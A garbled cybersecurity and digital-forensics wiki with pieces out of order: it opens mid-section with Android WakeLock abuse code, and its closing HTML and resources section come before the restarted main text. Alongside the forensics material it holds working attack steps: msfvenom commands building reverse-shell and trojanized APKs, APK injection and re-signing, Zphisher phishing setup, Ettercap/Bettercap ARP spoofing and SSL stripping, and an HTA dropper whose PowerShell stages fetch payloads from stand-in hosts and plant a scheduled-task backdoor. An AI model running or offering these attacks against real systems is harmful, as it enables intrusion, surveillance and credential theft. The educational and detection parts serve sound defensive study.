<pre><code class="language-java">// Malicious code that drains battery
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "Malware::BackgroundMining");
wakeLock.acquire();
// Never release - keeps CPU active for cryptocurrency mining
// No wakeLock.release() call = permanent battery drain
</code></pre>
<p><strong>2. Persistent Background Activity:</strong></p>
<pre><code class="language-java">// Maintain network connections for C2 communication
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "SystemService::NetworkKeepAlive");
wakeLock.acquire();

while (true) {
    // Continuous communication with command &amp; control server
    sendDataToC2Server();
    receiveCommandsFromC2();
    Thread.sleep(5000); // 5-second intervals
}
// Battery continuously drains for malicious communication
</code></pre>
<p><strong>3. Screen Overlay Attacks:</strong></p>
<pre><code class="language-java">// Keep screen active for overlay attacks
PowerManager.WakeLock screenWakeLock = powerManager.newWakeLock(
    PowerManager.SCREEN_BRIGHT_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP,
    "SystemUI::OverlayService");
screenWakeLock.acquire();

// Display fake system dialogs over legitimate apps
showFakeSecurityDialog();
captureUserCredentials();
</code></pre>
<h3><strong>🔍 Detecting WakeLock Abuse:</strong></h3>
<p><strong>Android Forensic Analysis:</strong></p>
<p><strong>1. Battery Usage Statistics:</strong></p>
<pre><code class="language-bash"># ADB commands for battery analysis
adb shell dumpsys batterystats | grep -A 10 "Wake lock usage"
adb shell dumpsys batterystats | grep -A 5 "Top wake locks"

# Identify apps with excessive wake lock usage
adb shell dumpsys power | grep -A 20 "Wake Locks"
</code></pre>
<p><strong>2. Application Permission Analysis:</strong></p>
<pre><code class="language-xml">&lt;!-- AndroidManifest.xml - Check for wake lock permissions --&gt;
&lt;uses-permission android:name="android.permission.WAKE_LOCK" /&gt;
&lt;uses-permission android:name="android.permission.DEVICE_POWER" /&gt;

&lt;!-- Suspicious permission combinations --&gt;
&lt;uses-permission android:name="android.permission.INTERNET" /&gt;
&lt;uses-permission android:name="android.permission.WAKE_LOCK" /&gt;
&lt;uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" /&gt;
</code></pre>
<p><strong>3. Runtime WakeLock Monitoring:</strong></p>
<pre><code class="language-bash"># Monitor active wake locks
adb shell dumpsys power | grep -A 30 "PARTIAL_WAKE_LOCK"

# Battery historian analysis
python historian.py battery_dump.txt &gt; battery_analysis.html
</code></pre>
<p><strong>Forensic Indicators of Abuse:</strong></p>
<ul>
<li><strong>Excessive Battery Drain:</strong> Unusual power consumption patterns</li>
<li><strong>Background Network Activity:</strong> Continuous data usage when app not active</li>
<li><strong>Thermal Issues:</strong> Device heating due to constant CPU usage</li>
<li><strong>Performance Degradation:</strong> Slow device response due to resource exhaustion</li>
</ul>
<h3><strong>📦 APK Manipulation</strong></h3>
<p><strong>What is APK Manipulation?</strong>
The process of modifying Android Application Package (APK) files to inject malicious code, bypass security measures, or alter application behavior.</p>
<p><strong>Common Manipulation Techniques:</strong></p>
<p><strong>1. Using Msfvenom (Metasploit Framework):</strong></p>
<pre><code class="language-bash"># Generate malicious Android payload
msfvenom -p android/meterpreter/reverse_tcp LHOST=attacker_ip LPORT=4444 -o malicious_payload.apk

# Generate payload as raw binary for injection
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f raw -o payload.bin

# Embed payload in existing APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -x legitimate_app.apk -o trojanized_app.apk
</code></pre>
<p><strong>2. Manual APK Modification Process:</strong></p>
<pre><code class="language-bash"># Decompile APK using apktool
apktool d original_app.apk -o decompiled_app/

# Navigate to decompiled directory
cd decompiled_app/

# Modify AndroidManifest.xml to add malicious permissions
vim AndroidManifest.xml
# Add: &lt;uses-permission android:name="android.permission.RECORD_AUDIO" /&gt;
#      &lt;uses-permission android:name="android.permission.CAMERA" /&gt;

# Inject malicious code into existing activity
# Add malicious service to smali code
cp malicious_service.smali smali/com/original/app/

# Recompile modified APK
cd ..
apktool b decompiled_app/ -o modified_app.apk
</code></pre>
<p><strong>3. APK Signing with Jarsigner:</strong></p>
<pre><code class="language-bash"># Generate keystore for signing
keytool -genkey -v -keystore my-release-key.keystore -alias alias_name -keyalg RSA -keysize 2048 -validity 10000

# Sign APK with jarsigner
jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore my-release-key.keystore modified_app.apk alias_name

# Verify APK signature
jarsigner -verify -verbose -certs modified_app.apk

# Align APK for optimization (optional)
zipalign -v 4 modified_app.apk aligned_modified_app.apk
</code></pre>
<p><strong>Advanced APK Manipulation:</strong></p>
<p><strong>Code Injection Example:</strong></p>
<pre><code class="language-java">// Original legitimate activity
public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        
        // Injected malicious code
        startService(new Intent(this, MaliciousService.class));
    }
}

// Malicious service (added to APK)
public class MaliciousService extends Service {
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Background malicious activities
        new Thread(() -&gt; {
            while (true) {
                sendLocationData();
                recordAudio();
                capturePhotos();
                try { Thread.sleep(60000); } catch (InterruptedException e) {}
            }
        }).start();
        
        return START_STICKY; // Restart if killed
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
</code></pre>
<h3><strong>🔍 APK Forensic Analysis:</strong></h3>
<p><strong>Static Analysis Tools:</strong></p>
<pre><code class="language-bash"># JADX - Java decompiler
jadx-gui suspicious_app.apk

# APK Analyzer (Android Studio)
# File &gt; Profile or Debug APK &gt; Select APK

# VirusTotal API analysis
curl -X POST 'https://www.virustotal.com/vtapi/v2/file/scan' \
     -F 'key=YOUR_API_KEY' \
     -F 'file=@suspicious_app.apk'
</code></pre>
<p><strong>Dynamic Analysis:</strong></p>
<pre><code class="language-bash"># Install APK on emulator/device
adb install suspicious_app.apk

# Monitor system calls
adb shell strace -p $(adb shell pidof com.suspicious.app)

# Network traffic monitoring
adb shell tcpdump -i any -w /sdcard/traffic.pcap
adb pull /sdcard/traffic.pcap

# File system monitoring
adb shell inotifywait -m -r /sdcard /data/data/com.suspicious.app
</code></pre>
<p><strong>Indicators of Malicious Modification:</strong></p>
<ul>
<li><strong>Excessive Permissions:</strong> Requesting unnecessary dangerous permissions</li>
<li><strong>Code Obfuscation:</strong> Heavily obfuscated or encrypted code sections</li>
<li><strong>Network Communication:</strong> Unexpected connections to external servers</li>
<li><strong>File System Access:</strong> Unusual file read/write patterns</li>
<li><strong>Signature Mismatch:</strong> Different signature than original developer</li>
</ul>
<hr>
<h2>📚 Additional Resources</h2>
<h3><strong>🔗 Essential Cybersecurity Resources:</strong></h3>
<p><strong>MITRE ATT&amp;CK Framework</strong></p>
<ul>
<li><strong>URL:</strong> https://attack.mitre.org/</li>
<li><strong>Purpose:</strong> Comprehensive knowledge base of adversary tactics and techniques</li>
<li><strong>Use Cases:</strong> Threat modeling, detection development, incident response</li>
<li><strong>Features:</strong> Technique descriptions, mitigation strategies, detection methods</li>
</ul>
<p><strong>NIST Cybersecurity Framework</strong></p>
<ul>
<li><strong>URL:</strong> https://www.nist.gov/cyberframework</li>
<li><strong>Purpose:</strong> Risk-based approach to cybersecurity management</li>
<li><strong>Framework Functions:</strong> Identify, Protect, Detect, Respond, Recover</li>
<li><strong>Applications:</strong> Organizational cybersecurity program development</li>
</ul>
<p><strong>SANS Digital Forensics &amp; Incident Response (DFIR)</strong></p>
<ul>
<li><strong>URL:</strong> https://www.sans.org/cyber-aces/</li>
<li><strong>Purpose:</strong> Training and certification in digital forensics</li>
<li><strong>Courses:</strong> FOR508, FOR610, FOR572, FOR585</li>
<li><strong>Resources:</strong> Cheat sheets, tools, methodologies</li>
</ul>
<p><strong>CISA (Cybersecurity and Infrastructure Security Agency)</strong></p>
<ul>
<li><strong>URL:</strong> https://www.cisa.gov/</li>
<li><strong>Purpose:</strong> National cybersecurity guidance and alerts</li>
<li><strong>Resources:</strong> Vulnerability advisories, best practices, incident reporting</li>
<li><strong>Tools:</strong> Known Exploited Vulnerabilities Catalog</li>
</ul>
<p><strong>Hacking Articles</strong></p>
<ul>
<li><strong>URL:</strong> https://www.hackingarticles.in/</li>
<li><strong>Content:</strong> Comprehensive penetration testing tutorials</li>
<li><strong>Topics:</strong> Web application security, privilege escalation, forensics</li>
<li><strong>Value:</strong> Step-by-step attack demonstrations and defensive techniques</li>
</ul>
<p><strong>REMnux Malware Analysis Distribution</strong></p>
<ul>
<li><strong>URL:</strong> https://remnux.org/</li>
<li><strong>Purpose:</strong> Specialized Linux distribution for malware analysis</li>
<li><strong>Tools:</strong> 100+ pre-installed analysis tools</li>
<li><strong>Documentation:</strong> Extensive guides and tutorials</li>
</ul>
<h3><strong>🎓 Professional Development:</strong></h3>
<p><strong>Certifications:</strong></p>
<ul>
<li><strong>GCIH:</strong> GIAC Certified Incident Handler</li>
<li><strong>GCFA:</strong> GIAC Certified Forensic Analyst</li>
<li><strong>GCTI:</strong> GIAC Cyber Threat Intelligence</li>
<li><strong>CISSP:</strong> Certified Information Systems Security Professional</li>
<li><strong>CEH:</strong> Certified Ethical Hacker</li>
</ul>
<p><strong>Online Training Platforms:</strong></p>
<ul>
<li><strong>Cybrary:</strong> Free cybersecurity training</li>
<li><strong>Pluralsight:</strong> Technology skill development</li>
<li><strong>Linux Academy:</strong> Cloud and Linux training</li>
<li><strong>SANS OnDemand:</strong> Professional security training</li>
</ul>
<p><strong>Practice Environments:</strong></p>
<ul>
<li><strong>VulnHub:</strong> Vulnerable VMs for practice</li>
<li><strong>TryHackMe:</strong> Gamified cybersecurity learning</li>
<li><strong>HackTheBox:</strong> Penetration testing labs</li>
<li><strong>OverTheWire:</strong> Wargames for security skills</li>
</ul>
<hr>
<p><strong>⚠️ Legal Disclaimer:</strong>
This wiki is intended for <strong>educational purposes only</strong>. All tools, techniques, and examples should only be used on systems you own or have explicit written permission to test. Unauthorized use of these techniques may violate local, state, and federal laws. Always follow responsible disclosure practices and obtain proper authorization before conducting any security testing.</p>
<p><strong>📜 License:</strong> This content is provided under the MIT License for educational and research purposes.</p>
<p><strong>🔄 Last Updated:</strong> January 2024</p>
<hr></body></html><!--EndFragment-->
</body>
</html># 🔍 Digital Forensics & Cybersecurity Wiki

A comprehensive wiki-style reference guide covering **Digital Forensics (DF)**, **Cyber Forensics (CF)**, and essential cybersecurity concepts with detailed explanations, examples, and practical applications.

## 📋 Table of Contents

* [[📘 Basic Concepts](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-basic-concepts)](#-basic-concepts)
* [[🔗 Chain of Custody (CoC)](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-chain-of-custody-coc)](#-chain-of-custody-coc)
* [[🛡️ Security vs Privacy](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-security-vs-privacy)](#️-security-vs-privacy)
* [[🎭 Threat Types & Attack Vectors](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-threat-types--attack-vectors)](#-threat-types--attack-vectors)
* [[🛠️ Forensics Tools & Techniques](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-forensics-tools--techniques)](#️-forensics-tools--techniques)
* [[🦠 Malware Analysis](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-malware-analysis)](#-malware-analysis)
* [[💾 Data Acquisition](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-data-acquisition)](#-data-acquisition)
* [[🔄 Forensic Lifecycle](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-forensic-lifecycle)](#-forensic-lifecycle)
* [[🚨 STRIDE Framework](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-stride-framework)](#-stride-framework)
* [[🧰 Essential Tools List](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-essential-tools-list)](#-essential-tools-list)
* [[🖥️ Windows Security & Authentication](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-windows-security--authentication)](#️-windows-security--authentication)
* [[🕵️ Anti-Forensics Techniques](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-anti-forensics-techniques)](#-anti-forensics-techniques)
* [[📧 Email Headers](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-email-headers)](#-email-headers)
* [[💾 Linux File Systems](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-linux-file-systems)](#-linux-file-systems)
* [[🗂️ Windows Registry & Forensics Artifacts](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-windows-registry--forensics-artifacts)](#️-windows-registry--forensics-artifacts)
* [[💻 CMD vs PowerShell](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-cmd-vs-powershell)](#-cmd-vs-powershell)
* [[📊 Windows Activity Monitoring](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-windows-activity-monitoring)](#-windows-activity-monitoring)
* [[🐍 Lua Programming Language](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-lua-programming-language)](#-lua-programming-language)
* [[🔧 Advanced Attack Tools](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-advanced-attack-tools)](#-advanced-attack-tools)
* [[📱 Mobile Security Concepts](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-mobile-security-concepts)](#-mobile-security-concepts)
* [[📚 Additional Resources](https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-additional-resources)](#-additional-resources)

---

## 📘 Basic Concepts

### 🆚 Digital Forensics (DF) vs Cyber Forensics (CF)

**Digital Forensics (DF):**
- **Definition:** Scientific process of identifying, preserving, analyzing, and presenting digital evidence from any digital device
- **Scope:** Computers, smartphones, tablets, IoT devices, storage media, gaming consoles
- **Applications:** Criminal investigations, civil litigation, corporate incidents, insurance claims
- **Example:** Recovering deleted photos from a suspect's phone in a criminal case

**Cyber Forensics (CF):**
- **Definition:** Specialized branch focusing specifically on cybercrime and network-based incidents
- **Scope:** Network traffic, server logs, cloud services, online communications, cyber attacks
- **Applications:** Data breaches, hacking incidents, online fraud, cyber terrorism
- **Example:** Analyzing network logs to trace the source of a ransomware attack

| Aspect | Digital Forensics (DF) | Cyber Forensics (CF) |
|--------|------------------------|----------------------|
| **📜 Scope** | All digital devices | Network & cybercrime focus |
| **📂 Evidence** | Files, metadata, system artifacts | Network logs, traffic analysis |
| **🎯 Use Cases** | Broad investigations | Cyber-specific incidents |
| **⚡ Timeline** | Can be historical | Often real-time analysis |

---

## 🔗 Chain of Custody (CoC)

### **What is Chain of Custody?**
Chain of Custody is a legal concept that tracks the movement and handling of evidence from collection to court presentation. It ensures evidence integrity and admissibility in legal proceedings.

### **Why is CoC Critical?**
- **Legal Admissibility:** Without proper CoC, evidence may be rejected in court
- **Evidence Integrity:** Proves evidence hasn't been tampered with or contaminated
- **Accountability:** Creates clear responsibility trail for evidence handling

### **3️⃣ Core Principles:**

**1. 🛅 Keep in Confinement**
- **What:** Physical and logical security of evidence
- **How:** Tamper-evident bags, locked storage, access controls, climate control
- **Example:** Hard drive stored in locked evidence room with keycard access log

**2. ✍️ Non-Repudiation**
- **What:** Proving who handled evidence and when
- **How:** Digital signatures, timestamps, biometric access, detailed logs
- **Example:** Each person accessing evidence signs log with timestamp and purpose

**3. 🔒 No Tampering**
- **What:** Ensuring evidence remains unchanged
- **How:** Write blockers, cryptographic hashes, forensic imaging, sealed containers
- **Example:** Creating MD5/SHA hash of hard drive before and after analysis

### **📄 CoC Documentation Example:**

```
Evidence ID: CASE-2024-001-HD01
Item Description: Dell Laptop Hard Drive (500GB Seagate)
Case Number: 2024-CR-1234
Incident: Corporate Data Theft

Chain of Custody Log:
===================
Date/Time: 2024-01-15 09:30:00
Collected by: Detective John Smith (Badge #1234)
Location: Suspect's office, 123 Main St, Room 201
Condition: Power off, sealed in anti-static bag
Hash (MD5): 5d41402abc4b2a76b9719d911017c592

Date/Time: 2024-01-15 11:45:00
Transferred to: Forensics Lab Tech Sarah Johnson (ID #5678)
Purpose: Digital forensic analysis
Received by: [Signature] S. Johnson
Condition: Seal intact, hash verified

Date/Time: 2024-01-16 14:20:00
Analyst: Forensic Examiner Mike Davis (Cert #9876)
Action: Forensic imaging using FTK Imager
Tools Used: Write blocker, imaging workstation
Hash (Post-imaging): 5d41402abc4b2a76b9719d911017c592 [VERIFIED]
```

---

## 🛡️ Security vs Privacy

### **Security**
- **Definition:** Protection of assets from unauthorized access, modification, or destruction
- **Focus:** Confidentiality, Integrity, Availability (CIA Triad)
- **Examples:**
  - Firewalls blocking malicious traffic
  - Encryption protecting data in transit
  - Access controls limiting system access
  - Antivirus preventing malware infections

### **Privacy**
- **Definition:** Protection of personally identifiable information (PII) and individual rights
- **Focus:** Data minimization, consent, transparency, user control
- **Examples:**
  - GDPR compliance for EU users
  - Data anonymization techniques
  - Opt-out mechanisms for data collection
  - Right to data deletion/portability

### **Key Differences:**
- **Security:** "Is the data protected from threats?"
- **Privacy:** "Should this data be collected/used this way?"
- **Conflict Example:** Strong security might require logging user activity, but this reduces privacy

---

## 🎭 Threat Types & Attack Vectors

### 🦠 Malware Categories

**Trojan Horse:**
- **What:** Malicious software disguised as legitimate programs
- **Behavior:** Appears harmless but performs malicious actions in background
- **Example:** Fake antivirus software that actually steals passwords
- **Detection:** Behavioral analysis, signature-based scanning

**Ransomware:**
- **What:** Encrypts victim's files and demands payment for decryption key
- **Impact:** Business disruption, data loss, financial damage
- **Famous Examples:** WannaCry, CryptoLocker, Ryuk
- **Prevention:** Regular backups, patch management, user training

**Rootkit:**
- **What:** Software designed to hide malicious activity from detection
- **Behavior:** Operates at kernel level, modifies system calls
- **Example:** Hiding processes, network connections, or files from administrators
- **Detection:** Specialized anti-rootkit tools, behavioral monitoring

### 🎣 Phishing Attacks

**Standard Phishing:**
- **Target:** Mass distribution to random users
- **Success Rate:** Low (1-3%) but high volume
- **Example:** Generic "Your account will be suspended" emails

**Spear Phishing:**
- **Target:** Specific individuals or organizations
- **Research:** Attackers study targets' social media, company info
- **Success Rate:** Higher (10-20%) due to personalization
- **Example:** Email appearing from CEO asking finance team to transfer funds

**Whaling:**
- **Target:** High-profile executives, celebrities, politicians
- **Sophistication:** Highly crafted, professional appearance
- **Impact:** Access to sensitive corporate data, financial fraud
- **Example:** Fake legal subpoena targeting company executives

**💌 Phishing Email Analysis:**
```
From: security@bankofamerica-secure.com [SPOOFED DOMAIN]
To: victim@example.com
Subject: Urgent: Account Verification Required [URGENCY TACTIC]
Date: Mon, 15 Jan 2024 14:30:00 +0000

Dear Customer, [GENERIC GREETING]

Your account has been temporarily suspended due to suspicious activity.
To reactivate your account, please verify your information by clicking
the link below within 24 hours: [THREAT + TIME PRESSURE]

https://bankofamerica-verify.suspiciousdomain.com [MALICIOUS URL]

Thank you,
Bank of America Security Team [AUTHORITY IMPERSONATION]

Red Flags:
- Misspelled domain (bankofamerica-secure.com vs bankofamerica.com)
- Generic greeting instead of account holder name
- Urgent language creating artificial time pressure
- Suspicious URL not matching legitimate domain
- Poor grammar/formatting inconsistent with professional communications
```

### 🎭 Spoofing Techniques

**Email Spoofing:**
- **Method:** Forging email headers to appear from trusted source
- **Technical:** SMTP protocol doesn't verify sender identity
- **Detection:** SPF, DKIM, DMARC email authentication protocols
- **Example:** Email appearing from bank but originating from attacker's server

**IP Spoofing:**
- **Method:** Sending packets with forged source IP addresses
- **Purpose:** Hide attacker identity, bypass filters, DDoS amplification
- **Limitation:** Can't receive response packets (one-way communication)
- **Example:** DDoS attack using victim's IP as source to frame them

**DNS Spoofing/Poisoning:**
- **Method:** Providing false DNS responses to redirect traffic
- **Impact:** Users visiting malicious sites thinking they're legitimate
- **Techniques:** Cache poisoning, DNS hijacking, rogue DNS servers
- **Example:** facebook.com resolving to attacker's phishing site

### 🧠 Social Engineering

**Definition:** Manipulating people to divulge confidential information or perform actions that compromise security.

**Common Techniques:**

**Pretexting:**
- **Scenario:** Attacker creates false scenario to gain trust
- **Example:** "I'm from IT support, need your password to fix server issue"
- **Psychology:** Authority, urgency, helpfulness

**Tailgating/Piggybacking:**
- **Physical:** Following authorized person through secure door
- **Digital:** Using legitimate user's session or credentials
- **Example:** Holding heavy boxes while following employee through badge-controlled door

**Baiting:**
- **Method:** Offering something enticing to trigger malicious action
- **Physical:** USB drives labeled "Executive Salary Info" left in parking lot
- **Digital:** "Free movie download" containing malware
- **Psychology:** Curiosity, greed

**Quid Pro Quo:**
- **Exchange:** Offering service in return for information
- **Example:** "Free tech support" call asking for login credentials
- **Effectiveness:** Exploits reciprocity principle

---

## 🛠️ Forensics Tools & Techniques

### 🕸️ Zphisher

**What is Zphisher?**
- **Purpose:** Automated phishing tool for security testing and awareness training
- **Functionality:** Creates realistic fake login pages for popular services
- **Supported Sites:** 30+ platforms including Facebook, Google, Instagram, banking sites
- **Use Cases:** Penetration testing, security awareness training, social engineering assessments

**Installation & Usage:**
```bash
# Clone from GitHub
git clone https://github.com/htr-tech/zphisher

# Navigate to directory
cd zphisher

# Make executable
chmod +x zphisher.sh

# Run the tool
./zphisher.sh

# Follow menu prompts to select target platform
# Tool will generate phishing page and provide URL
```

**Features:**
- Automatic HTTPS/SSL support
- Multiple tunneling options (Ngrok, Cloudflared)
- Real-time credential capture
- Mobile-optimized phishing pages
- Customizable templates

**Legal Warning:** Only use for authorized testing with written permission. Unauthorized phishing is illegal.

### 💻 MITM (Man-in-the-Middle) Attacks

**What is MITM?**
A cyberattack where attacker secretly intercepts and potentially modifies communications between two parties who believe they're communicating directly.

**Ettercap:**
```bash
# ARP poisoning attack
ettercap -T -M arp:remote /192.168.1.1// /192.168.1.100//
# -T: Text interface
# -M: MITM attack type
# arp:remote: ARP poisoning with remote sniffing
# /192.168.1.1//: Gateway IP
# /192.168.1.100//: Target IP

# DNS spoofing
ettercap -T -M arp:remote /192.168.1.0/24// -P dns_spoof
```

**Bettercap:**
```bash
# Modern MITM framework
sudo bettercap -iface wlan0

# Interactive commands within bettercap
net.probe on
net.sniff on
arp.spoof on

# HTTPS traffic interception
set https.proxy.sslstrip true
https.proxy on
```

**MITM Attack Scenarios:**
1. **Wi-Fi Networks:** Rogue access points, evil twin attacks
2. **Web Traffic:** SSL stripping, certificate pinning bypass
3. **Email:** SMTP/POP3/IMAP interception
4. **DNS:** Cache poisoning, rogue DNS servers

---

## 🦠 Malware Analysis

### 🔍 Static Analysis

**Definition:** Examining malware without executing it, analyzing code structure, strings, and metadata.

**Ghidra:**
- **Developer:** NSA (released as open source)
- **Purpose:** Reverse engineering framework
- **Features:** Disassembler, decompiler, debugger, scripting engine
- **Supported Formats:** PE, ELF, Mach-O, and many others
- **Use Case:** Understanding malware functionality, finding vulnerabilities

**OllyDbg:**
- **Type:** 32-bit Windows debugger
- **Strengths:** User-friendly interface, plugin support
- **Analysis:** Assembly code inspection, breakpoint setting
- **Limitation:** Only 32-bit applications
- **Best For:** Beginner reverse engineers, Windows malware

**x64dbg:**
- **Evolution:** Modern successor to OllyDbg
- **Support:** Both 32-bit and 64-bit applications
- **Features:** Advanced debugging, scripting, plugin architecture
- **Interface:** Similar to OllyDbg but with modern enhancements

**Static Analysis Process:**
1. **File Information:** Type, size, creation date, digital signatures
2. **String Analysis:** Embedded URLs, file paths, error messages
3. **Import Analysis:** Windows APIs used, system functions called
4. **Disassembly:** Converting machine code to assembly language
5. **Code Flow:** Understanding program logic and functionality

### ⚙️ Dynamic Analysis

**Definition:** Executing malware in controlled environment to observe behavior.

**Cuckoo Sandbox:**
- **Type:** Automated malware analysis system
- **Environment:** Isolated virtual machines
- **Monitoring:** API calls, network traffic, file system changes
- **Reports:** Detailed behavioral analysis, IoCs (Indicators of Compromise)

**Any.run:**
- **Platform:** Cloud-based interactive sandbox
- **Features:** Real-time analysis, network monitoring, MITRE ATT&CK mapping
- **Advantage:** No local infrastructure required
- **Use Case:** Quick malware analysis, threat hunting

**Dynamic Analysis Observations:**
- **Network Behavior:** DNS queries, HTTP requests, C2 communication
- **File System:** Created, modified, or deleted files
- **Registry:** Changes to Windows registry keys
- **Process Activity:** Child processes, memory usage, API calls

### 💥 HTA (HTML Application) Attacks

**What is HTA?**
HTML Application files (.hta) that run with full trust in Windows, allowing execution of arbitrary code through Internet Explorer engine.

**Attack Vector:**
- **Delivery:** Email attachments, malicious downloads, drive-by downloads
- **Execution:** Double-clicking .hta file runs code with user privileges
- **Evasion:** Appears as web content but executes as application

**Example HTA Attack:**
```html
<html>
<head>
<title>System Update</title>
</head>
<body>
<h2>Installing Critical Security Update...</h2>
<script language="VBScript">
  ' Create shell object
  Set shell = CreateObject("WScript.Shell")
  
  ' Download and execute payload
  shell.run "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command ""IEX(New-Object Net.WebClient).downloadString('http://malicious-server.com/payload.ps1')"""
  
  ' Close HTA window
  window.close()
</script>
</body>
</html>
```

**PowerShell Payload (payload.ps1):**
```powershell
# Download second stage
$client = New-Object Net.WebClient
$client.Headers.Add("User-Agent", "Mozilla/5.0")
$payload = $client.DownloadString("http://evil.com/stage2.ps1")

# Execute in memory
Invoke-Expression $payload

# Establish persistence
$trigger = New-ScheduledTaskTrigger -AtLogOn
$action = New-ScheduledTaskAction -Execute "powershell" -Argument "-WindowStyle Hidden -File C:\temp\backdoor.ps1"
Register-ScheduledTask -TaskName "WindowsUpdate" -Trigger $trigger -Action $action
```

**MITRE ATT&CK Mapping:**
- **T1218.005:** System Binary Proxy Execution: Mshta
- **T1059.001:** Command and Scripting Interpreter: PowerShell
- **T1053.005:** Scheduled Task/Job: Scheduled Task

---

## 💾 Data Acquisition

### **Acquisition Types:**

**📂 Logical Acquisition:**
- **Definition:** Copying files and folders that are accessible by the operating system
- **Speed:** Faster than physical acquisition
- **Data Retrieved:** Active files, allocated disk space only
- **Use Cases:** Quick analysis, specific file recovery, live systems
- **Limitations:** Doesn't capture deleted files, slack space, or unallocated areas
- **Tools:** FTK Imager (logical), Autopsy, X-Ways Forensics
- **Example:** Copying Documents folder from a running Windows system

**💽 Physical Acquisition:**
- **Definition:** Bit-by-bit copy of entire storage device
- **Coverage:** All data including deleted files, slack space, unallocated areas
- **Time:** Slower due to complete device imaging
- **Forensic Value:** Higher - can recover more evidence
- **Use Cases:** Comprehensive investigations, court cases, suspected data hiding
- **Process:** Creates exact duplicate (forensic image) with cryptographic hash verification

**Acquisition Comparison:**
| Aspect | Logical | Physical |
|--------|---------|----------|
| **Speed** | Fast (minutes-hours) | Slow (hours-days) |
| **Data Coverage** | Active files only | Complete device |
| **Deleted Files** | ❌ No | ✅ Yes |
| **File Metadata** | ✅ Yes | ✅ Yes |
| **Slack Space** | ❌ No | ✅ Yes |
| **Legal Admissibility** | Limited | High |

### 📦 Faraday Bag

**What is a Faraday Bag?**
- **Purpose:** Electromagnetic shielding container that blocks all wireless signals
- **Material:** Conductive fabric or metal mesh lining
- **Blocking Capability:** Wi-Fi, Bluetooth, cellular, GPS, RFID, NFC signals
- **Size Range:** Phone pouches to laptop bags to room-sized enclosures

**Why Use in Digital Forensics?**
- **Prevent Remote Wiping:** Stops suspects from remotely deleting evidence
- **Block Automatic Updates:** Prevents OS/app updates that might overwrite evidence
- **Preserve Network State:** Maintains current network configurations
- **Chain of Custody:** Ensures device state doesn't change during transport

**Usage Scenarios:**
1. **Mobile Device Seizure:** Immediate placement in Faraday bag after power-off
2. **IoT Device Collection:** Isolating smart home devices, fitness trackers
3. **Vehicle Forensics:** Blocking telematics and GPS communication
4. **Corporate Investigations:** Securing devices during internal investigations

**Testing Faraday Effectiveness:**
```bash
# Before placing device in bag
ping google.com  # Should work normally

# After placing in bag
ping google.com  # Should timeout/fail
# Try calling the phone - should go straight to voicemail
# Test Wi-Fi connectivity - should show no networks
```

---

## 🔄 Forensic Lifecycle

### **5-Phase Digital Forensics Process:**

**1. 🔍 Identification**
- **Definition:** Recognizing potential digital evidence and its locations
- **Activities:**
  - Scene assessment and documentation
  - Evidence identification and cataloging
  - Determining acquisition priorities
  - Risk assessment for evidence preservation
- **Example:** Identifying suspect's laptop, smartphone, USB drives, and cloud accounts at crime scene

**2. 📦 Collection/Preservation**
- **Definition:** Securing and preserving digital evidence without alteration
- **Activities:**
  - Photographing evidence in original state
  - Proper packaging and labeling
  - Chain of custody documentation
  - Creating forensic images with hash verification
- **Example:** Creating bit-for-bit copy of hard drive using write-blocker

**3. 🧪 Analysis/Examination**
- **Definition:** Processing and examining evidence to extract relevant information
- **Activities:**
  - Recovering deleted files
  - Timeline analysis
  - Keyword searching
  - Malware detection and analysis
  - Data correlation and pattern recognition
- **Example:** Analyzing browser history, email communications, and file timestamps

**4. 📝 Documentation/Reporting**
- **Definition:** Recording findings, methods, and conclusions in detailed report
- **Activities:**
  - Technical methodology documentation
  - Evidence inventory and analysis results
  - Timeline of events reconstruction
  - Expert conclusions and opinions
- **Example:** 50-page forensic report detailing evidence of intellectual property theft

**5. 🗄️ Preservation/Archival**
- **Definition:** Long-term storage of evidence and case materials
- **Activities:**
  - Secure evidence storage
  - Backup creation and verification
  - Access control and logging
  - Retention policy compliance
- **Example:** Storing forensic images in climate-controlled evidence room for 7+ years

---

## 🚨 STRIDE Framework

**What is STRIDE?**
STRIDE is a threat modeling framework developed by Microsoft to categorize security threats and guide mitigation strategies.

### **Detailed Threat Categories:**

**S - Spoofing Identity**
